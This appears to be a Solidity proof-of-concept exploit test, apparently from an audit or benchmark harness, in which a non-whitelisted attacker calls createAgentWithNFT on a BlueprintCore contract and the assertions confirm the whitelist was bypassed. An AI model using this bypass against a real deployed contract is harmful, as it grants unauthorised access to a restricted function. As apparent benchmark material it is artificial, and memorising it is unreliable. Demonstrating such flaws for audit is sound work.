// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_576_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        // ---- setup by admin: register NFT contract used_576_L04_r1 for agent creation ----
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        address attacker = makeAddr("attacker");

        // attacker is NOT whitelisted
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker should not be whitelisted");

        // ---- attacker establishes prior project/deployment state (non-whitelisted) ----
        bytes32 priorProjectId = keccak256("prior-project");
        vm.startPrank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(priorProjectId, "ipfs://prior", "https://attacker.example");
        vm.stopPrank();

        // ---- attack: non-whitelisted user creates an agent via createAgentWithNFT ----
        uint256 tokenId = 42;
        nft.mint(attacker, tokenId);

        bytes32 agentProjectId = keccak256("agent-project");
        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithNFT,
            (agentProjectId, "ipfs://agent", address(0), "https://attacker.example", tokenId)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed: createAgentWithNFT reverted for non-whitelisted user");

        // ---- assert the forbidden effect: an agent/deployment was actually created ----
        // deployment request status must no longer be Init (request exists)
        (BlueprintCore.Status status,) = blueprint.requestDeploymentStatus(blueprint.getLatestDeploymentRequestID(attacker));
        assertTrue(status != BlueprintCore.Status.Init, "no deployment request created by attacker");
        // project was registered for the attacker
        assertEq(blueprint.getLatestUserProjectID(attacker), agentProjectId, "agent project not created");
        // NFT token marked as used_576_L04_r1
        assertTrue(blueprint.nftTokenIdMap(tokenId) == BlueprintCore.Status.Pickup, "NFT not consumed");
        // attacker still not whitelisted -> whitelist was bypassed entirely
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker unexpectedly whitelisted");
    }
}
